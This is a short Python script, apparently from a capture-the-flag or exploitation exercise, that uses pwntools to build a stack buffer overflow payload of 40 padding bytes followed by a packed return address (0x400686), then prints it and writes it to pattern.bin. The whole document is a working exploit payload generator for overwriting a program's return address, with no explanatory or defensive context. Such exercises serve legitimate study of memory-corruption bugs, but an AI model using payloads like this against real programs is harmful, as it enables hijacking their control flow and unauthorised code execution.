from pwn import *
payload = b'A'*40 + p64(0x400686)
print(payload)
open('pattern.bin','wb').write(payload)
